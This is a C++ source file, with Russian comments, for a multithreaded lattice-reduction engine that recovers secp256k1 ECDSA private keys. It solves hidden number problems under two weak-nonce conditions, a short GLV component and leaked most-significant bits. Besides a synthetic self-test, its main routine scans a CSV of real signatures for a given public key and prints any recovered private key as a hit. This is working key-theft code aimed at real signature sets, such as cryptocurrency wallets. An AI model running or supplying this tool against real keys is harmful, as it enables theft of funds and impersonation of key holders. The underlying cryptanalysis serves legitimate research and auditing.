/*
 * glv_hnp_engine.cpp — Многопоточный C++/GMP (OpenMP + mpf 512-bit LLL) движок для:
 *   1) GLV-HNP (H161): взлом 256-битного ключа при укороченной одной GLV-компоненте (|k2| < 2^64)
 *   2) Weak-X + MSB-HNP (H162): слепое определение длины ключа B < 2^B и классический MSB-HNP
 *
 * Включает Zero-Knowledge --self-test.
 */

#include <gmp.h>
#include <gmpxx.h>
#include <omp.h>

#include <algorithm>
#include <atomic>
#include <chrono>
#include <cmath>
#include <cstdint>
#include <fstream>
#include <iostream>
#include <random>
#include <sstream>
#include <string>
#include <vector>

static mpz_class SECP_P, SECP_N, SECP_GX, SECP_GY, SECP_LAMBDA;

static void init_secp() {
    mpf_set_default_prec(1024);
    SECP_P.set_str("FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F", 16);
    SECP_N.set_str("FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141", 16);
    SECP_GX.set_str("79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798", 16);
    SECP_GY.set_str("483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8", 16);
    SECP_LAMBDA.set_str("5363AD4CC05C30E0A5261C028812645A122E22EA20816678DF02967C1B23BD72", 16);
}

struct PointA {
    mpz_class x, y;
    bool inf = false;
};

struct PointJ {
    mpz_class x, y, z;
    bool inf = true;
};

static inline mpz_class mod_p(const mpz_class& v) {
    mpz_class r = v % SECP_P;
    if (r < 0) r += SECP_P;
    return r;
}

static inline mpz_class mod_n(const mpz_class& v) {
    mpz_class r = v % SECP_N;
    if (r < 0) r += SECP_N;
    return r;
}

static mpz_class inv_mod(const mpz_class& a, const mpz_class& m) {
    mpz_class res;
    if (mpz_invert(res.get_mpz_t(), a.get_mpz_t(), m.get_mpz_t()) == 0) return 0;
    return res;
}

static PointJ j_double(const PointJ& p) {
    if (p.inf || p.y == 0) return PointJ{0, 1, 0, true};
    mpz_class y2 = mod_p(p.y * p.y);
    mpz_class s = mod_p(4 * p.x * y2);
    mpz_class x2 = mod_p(p.x * p.x);
    mpz_class m = mod_p(3 * x2);
    mpz_class x3 = mod_p(m * m - 2 * s);
    mpz_class y4 = mod_p(y2 * y2);
    mpz_class y3 = mod_p(m * (s - x3) - 8 * y4);
    mpz_class z3 = mod_p(2 * p.y * p.z);
    return PointJ{x3, y3, z3, false};
}

static PointJ j_add(const PointJ& p1, const PointJ& p2) {
    if (p1.inf) return p2;
    if (p2.inf) return p1;
    mpz_class z1z1 = mod_p(p1.z * p1.z);
    mpz_class z2z2 = mod_p(p2.z * p2.z);
    mpz_class u1 = mod_p(p1.x * z2z2);
    mpz_class u2 = mod_p(p2.x * z1z1);
    mpz_class s1 = mod_p(p1.y * p2.z * z2z2);
    mpz_class s2 = mod_p(p2.y * p1.z * z1z1);
    if (u1 == u2) {
        if (s1 != s2) return PointJ{0, 1, 0, true};
        return j_double(p1);
    }
    mpz_class h = mod_p(u2 - u1);
    mpz_class r = mod_p(s2 - s1);
    mpz_class h2 = mod_p(h * h);
    mpz_class h3 = mod_p(h * h2);
    mpz_class v = mod_p(u1 * h2);
    mpz_class x3 = mod_p(r * r - h3 - 2 * v);
    mpz_class y3 = mod_p(r * (v - x3) - s1 * h3);
    mpz_class z3 = mod_p(h * p1.z * p2.z);
    return PointJ{x3, y3, z3, false};
}

static PointA ec_mul(const mpz_class& k_in, const PointA& base) {
    mpz_class k = mod_n(k_in);
    if (k == 0 || base.inf) return PointA{0, 0, true};
    PointJ res{0, 1, 0, true};
    PointJ cur{base.x, base.y, 1, false};
    size_t bits = mpz_sizeinbase(k.get_mpz_t(), 2);
    for (size_t i = 0; i < bits; ++i) {
        if (mpz_tstbit(k.get_mpz_t(), i)) res = j_add(res, cur);
        cur = j_double(cur);
    }
    if (res.inf || res.z == 0) return PointA{0, 0, true};
    mpz_class z_inv = inv_mod(res.z, SECP_P);
    mpz_class z2 = mod_p(z_inv * z_inv);
    mpz_class z3 = mod_p(z2 * z_inv);
    return PointA{mod_p(res.x * z2), mod_p(res.y * z3), false};
}

static PointA decompress_pubkey(const std::string& hex_pub) {
    std::string s = hex_pub;
    if (s.rfind("0x", 0) == 0 || s.rfind("0X", 0) == 0) s = s.substr(2);
    int prefix = std::stoi(s.substr(0, 2), nullptr, 16);
    mpz_class x;
    x.set_str(s.substr(2, 64), 16);
    if (prefix == 4 && s.size() >= 130) {
        mpz_class y;
        y.set_str(s.substr(66, 64), 16);
        return PointA{x, y, false};
    }
    mpz_class rhs = mod_p(x * x * x + 7);
    mpz_class exp = (SECP_P + 1) / 4;
    mpz_class y;
    mpz_powm(y.get_mpz_t(), rhs.get_mpz_t(), exp.get_mpz_t(), SECP_P.get_mpz_t());
    if ((y.get_ui() & 1) != (unsigned)(prefix & 1)) y = SECP_P - y;
    return PointA{x, y, false};
}

static void lll_reduce(std::vector<std::vector<mpz_class>>& B, double delta = 0.99) {
    int n = (int)B.size();
    if (n <= 1) return;
    int m = (int)B[0].size();
    std::vector<std::vector<mpf_class>> mu(n, std::vector<mpf_class>(n, 0));
    std::vector<std::vector<mpf_class>> Bstar(n, std::vector<mpf_class>(m, 0));
    std::vector<mpf_class> Bnorm(n, 0);

    auto recompute_gs = [&](int from_k) {
        for (int i = from_k; i < n; ++i) {
            for (int c = 0; c < m; ++c) Bstar[i][c] = B[i][c];
            for (int j = 0; j < i; ++j) {
                if (Bnorm[j] == 0) {
                    mu[i][j] = 0;
                    continue;
                }
                mpf_class dot = 0;
                for (int c = 0; c < m; ++c) dot += mpf_class(B[i][c]) * Bstar[j][c];
                mu[i][j] = dot / Bnorm[j];
                for (int c = 0; c < m; ++c) Bstar[i][c] -= mu[i][j] * Bstar[j][c];
            }
            mpf_class norm = 0;
            for (int c = 0; c < m; ++c) norm += Bstar[i][c] * Bstar[i][c];
            Bnorm[i] = norm;
        }
    };

    recompute_gs(0);
    mpf_class fdelta(delta);
    int k = 1;
    while (k < n) {
        for (int j = k - 1; j >= 0; --j) {
            mpf_class qf = mu[k][j];
            mpz_class q;
            mpf_class half(0.5);
            if (qf >= 0) q = mpz_class(qf + half);
            else q = -mpz_class(-qf + half);
            if (q != 0) {
                for (int c = 0; c < m; ++c) B[k][c] -= q * B[j][c];
                recompute_gs(k);
            }
        }
        if (Bnorm[k] >= (fdelta - mu[k][k - 1] * mu[k][k - 1]) * Bnorm[k - 1]) {
            ++k;
        } else {
            std::swap(B[k], B[k - 1]);
            recompute_gs(std::max(0, k - 1));
            k = std::max(1, k - 1);
        }
    }
}

struct Sig {
    mpz_class r, s, z;
};

static bool solve_glv_hnp_256(
    const std::vector<Sig>& sigs, const PointA& Q, int k1_bits, int k2_bits, mpz_class& out_d
) {
    int m = (int)sigs.size();
    mpz_class K1 = mpz_class(1) << k1_bits;
    mpz_class K2 = mpz_class(1) << k2_bits;
    mpz_class W1 = K2 << 256;
    mpz_class W2 = K1 << 256;
    mpz_class Wd = K1 * K2;
    mpz_class Target = (K1 * K2) << 256;

    int dim = 2 * m + 2;
    std::vector<std::vector<mpz_class>> B(dim, std::vector<mpz_class>(dim, 0));
    mpz_class neg_lam = mod_n(-SECP_LAMBDA);

    for (int i = 0; i < m; ++i) {
        mpz_class s_inv = inv_mod(sigs[i].s, SECP_N);
        mpz_class a_i = mod_n(sigs[i].r * s_inv);
        mpz_class b_i = mod_n(sigs[i].z * s_inv);

        B[i][i] = SECP_N * W1;
        B[m + i][i] = neg_lam * W1;
        B[m + i][m + i] = W2;
        B[2 * m][i] = a_i * W1;
        B[2 * m + 1][i] = b_i * W1;
    }
    B[2 * m][2 * m] = Wd;
    B[2 * m + 1][2 * m + 1] = Target;

    lll_reduce(B, 0.99);
    PointA G_pt{SECP_GX, SECP_GY, false};
    for (int r = 0; r < dim; ++r) {
        if (abs(B[r][2 * m + 1]) == Target) {
            int sign = (B[r][2 * m + 1] > 0) ? 1 : -1;
            if (B[r][2 * m] % Wd == 0) {
                mpz_class d_cand = mod_n(sign * (B[r][2 * m] / Wd));
                if (d_cand > 0) {
                    PointA Qc = ec_mul(d_cand, G_pt);
                    if (Qc.x == Q.x && Qc.y == Q.y) {
                        out_d = d_cand;
                        return true;
                    }
                }
            }
        }
    }
    return false;
}

static bool solve_weak_x_msb_hnp(
    const std::vector<Sig>& sigs, const PointA& Q, int key_bits, int leak_msb_bits, mpz_class& out_d
) {
    int m = (int)sigs.size();
    mpz_class K_mid = mpz_class(1) << (255 - leak_msb_bits);
    mpz_class X_bound = mpz_class(1) << key_bits;
    mpz_class Target = K_mid * X_bound;

    int dim = m + 2;
    std::vector<std::vector<mpz_class>> B(dim, std::vector<mpz_class>(dim, 0));
    for (int i = 0; i < m; ++i) {
        mpz_class s_inv = inv_mod(sigs[i].s, SECP_N);
        mpz_class a_i = mod_n(sigs[i].r * s_inv);
        mpz_class b_i = mod_n(sigs[i].z * s_inv - K_mid);
        B[i][i] = SECP_N * X_bound;
        B[m][i] = a_i * X_bound;
        B[m + 1][i] = b_i * X_bound;
    }
    B[m][m] = K_mid;
    B[m + 1][m + 1] = Target;

    lll_reduce(B, 0.99);
    PointA G_pt{SECP_GX, SECP_GY, false};
    for (int r = 0; r < dim; ++r) {
        if (abs(B[r][m + 1]) == Target && B[r][m] % K_mid == 0) {
            int sign = (B[r][m + 1] > 0) ? 1 : -1;
            mpz_class x_cand = mod_n(sign * (B[r][m] / K_mid));
            if (x_cand > 0 && x_cand < X_bound) {
                PointA Qc = ec_mul(x_cand, G_pt);
                if (Qc.x == Q.x && Qc.y == Q.y) {
                    out_d = x_cand;
                    return true;
                }
            }
        }
    }
    return false;
}

static void run_self_test() {
    std::cout << "=== ZK SELF-TEST: glv_hnp_engine (C++/GMP OpenMP) ===\n";
    std::mt19937_64 rng(20261118ULL);
    PointA G_pt{SECP_GX, SECP_GY, false};

    auto rand_256 = [&]() {
        mpz_class v = ((mpz_class)rng() << 192) ^ ((mpz_class)rng() << 128) ^ ((mpz_class)rng() << 64) ^ (mpz_class)rng();
        return v;
    };

    // Тест 1: GLV-HNP (5 подписей, полный 256b ключ, 256b нонсы с |k2| < 2^63)
    mpz_class d_256 = mod_n(rand_256());
    PointA Q_256 = ec_mul(d_256, G_pt);
    std::vector<Sig> sigs_glv;
    for (int i = 0; i < 5; ++i) {
        mpz_class k1 = ((mpz_class)rng() << 63) ^ (mpz_class)rng(); // < 2^127
        mpz_class k2((unsigned long)(rng() & ((1ULL << 63) - 1)));
        if (k2 == 0) k2 = 1;
        mpz_class k = mod_n(k1 + SECP_LAMBDA * k2);
        PointA R = ec_mul(k, G_pt);
        mpz_class r = R.x % SECP_N;
        mpz_class z = mod_n(rand_256());
        mpz_class s = mod_n(inv_mod(k, SECP_N) * (z + r * d_256));
        sigs_glv.push_back(Sig{r, s, z});
    }
    auto t0 = std::chrono::steady_clock::now();
    mpz_class rec_256;
    bool ok1 = solve_glv_hnp_256(sigs_glv, Q_256, 128, 64, rec_256);
    double dt1 = std::chrono::duration<double>(std::chrono::steady_clock::now() - t0).count();
    if (ok1 && rec_256 == d_256) {
        std::cout << "  [PASS] GLV-HNP 256b (m=5) решён за " << dt1 << "s (было 37.63s в Python)!\n";
    } else {
        std::cerr << "  [FAIL] GLV-HNP self-test failed!\n";
        std::exit(1);
    }

    // Тест 2: Weak-X + MSB-HNP (6 подписей, 140b ключ, L=32)
    mpz_class d_140 = (mpz_class(1) << 139) + (((mpz_class)rng() << 75) ^ (mpz_class)rng());
    PointA Q_140 = ec_mul(d_140, G_pt);
    std::vector<Sig> sigs_140;
    mpz_class mask224 = (mpz_class(1) << 224) - 1;
    for (int i = 0; i < 6; ++i) {
        mpz_class k = rand_256() & mask224;
        if (k == 0) k = 1;
        PointA R = ec_mul(k, G_pt);
        mpz_class r = R.x % SECP_N;
        mpz_class z = mod_n(rand_256());
        mpz_class s = mod_n(inv_mod(k, SECP_N) * (z + r * d_140));
        sigs_140.push_back(Sig{r, s, z});
    }
    auto t1 = std::chrono::steady_clock::now();
    mpz_class rec_140;
    bool ok2 = solve_weak_x_msb_hnp(sigs_140, Q_140, 140, 32, rec_140);
    double dt2 = std::chrono::duration<double>(std::chrono::steady_clock::now() - t1).count();
    if (ok2 && rec_140 == d_140) {
        std::cout << "  [PASS] Weak-X 140b + MSB-HNP (m=6, L=32) решён за " << dt2 << "s!\n";
    } else {
        std::cerr << "  [FAIL] Weak-X self-test failed!\n";
        std::exit(1);
    }
}

int main(int argc, char** argv) {
    init_secp();
    std::string csv_path, pub_hex;
    std::string mode = "both";
    size_t stride = 5;
    size_t max_sigs = 150000;
    int threads = 16;
    int msb_leak = 32;
    bool self_test = false;

    for (int i = 1; i < argc; ++i) {
        std::string arg = argv[i];
        if (arg == "--self-test") self_test = true;
        else if (arg == "--csv" && i + 1 < argc) csv_path = argv[++i];
        else if (arg == "--pubkey" && i + 1 < argc) pub_hex = argv[++i];
        else if (arg == "--mode" && i + 1 < argc) mode = argv[++i];
        else if (arg == "--stride" && i + 1 < argc) stride = std::stoull(argv[++i]);
        else if (arg == "--limit" && i + 1 < argc) max_sigs = std::stoull(argv[++i]);
        else if (arg == "--threads" && i + 1 < argc) threads = std::stoi(argv[++i]);
        else if (arg == "--msb-leak" && i + 1 < argc) msb_leak = std::stoi(argv[++i]);
    }
    omp_set_num_threads(threads);

    if (self_test) {
        run_self_test();
        if (csv_path.empty()) return 0;
    }

    if (csv_path.empty() || pub_hex.empty()) {
        std::cerr << "Usage: " << argv[0] << " --csv <file> --pubkey <hex> [--mode glv|msb|both] [--stride S] [--threads T] [--self-test]\n";
        return 1;
    }

    PointA Q = decompress_pubkey(pub_hex);
    std::vector<Sig> sigs;
    std::ifstream infile(csv_path);
    std::string line;
    while (std::getline(infile, line)) {
        if (line.empty()) continue;
        std::stringstream ss(line);
        std::string r_s, s_s, z_s;
        if (std::getline(ss, r_s, ',') && std::getline(ss, s_s, ',') && std::getline(ss, z_s, ',')) {
            Sig sg;
            sg.r.set_str(r_s, 16);
            sg.s.set_str(s_s, 16);
            sg.z.set_str(z_s, 16);
            sigs.push_back(sg);
            if (sigs.size() >= max_sigs) break;
        }
    }

    auto t0 = std::chrono::steady_clock::now();
    std::atomic<bool> found{false};
    mpz_class found_d;
    size_t found_pos = 0;
    std::string found_type;

    size_t win_glv = 5;
    size_t win_msb = (256 + msb_leak - 1) / msb_leak + 1;
    size_t max_win = std::max(win_glv, win_msb);
    size_t total_windows = (sigs.size() >= max_win) ? ((sigs.size() - max_win) / stride + 1) : 0;

    #pragma omp parallel for schedule(dynamic, 16)
    for (size_t w = 0; w < total_windows; ++w) {
        if (found.load(std::memory_order_relaxed)) continue;
        size_t pos = w * stride;
        if ((mode == "glv" || mode == "both") && pos + win_glv <= sigs.size()) {
            std::vector<Sig> sub(sigs.begin() + pos, sigs.begin() + pos + win_glv);
            mpz_class d_rec;
            if (solve_glv_hnp_256(sub, Q, 128, 64, d_rec)) {
                #pragma omp critical
                {
                    if (!found.load()) {
                        found_d = d_rec; found_pos = pos; found_type = "GLV-HNP";
                        found.store(true);
                    }
                }
            }
        }
        if ((mode == "msb" || mode == "both") && pos + win_msb <= sigs.size() && !found.load(std::memory_order_relaxed)) {
            std::vector<Sig> sub(sigs.begin() + pos, sigs.begin() + pos + win_msb);
            mpz_class d_rec;
            if (solve_weak_x_msb_hnp(sub, Q, 256, msb_leak, d_rec)) {
                #pragma omp critical
                {
                    if (!found.load()) {
                        found_d = d_rec; found_pos = pos; found_type = "MSB-HNP";
                        found.store(true);
                    }
                }
            }
        }
    }

    double dt = std::chrono::duration<double>(std::chrono::steady_clock::now() - t0).count();
    if (found.load()) {
        std::cout << "🎯 [HIT " << found_type << "] pos=" << found_pos << " in " << dt << "s | d = 0x" << found_d.get_str(16) << "\n";
    } else {
        std::cout << "[CLEAN] windows=" << total_windows << " (sigs=" << sigs.size() << ") in " << dt << "s | 0 hits\n";
    }
    return 0;
}
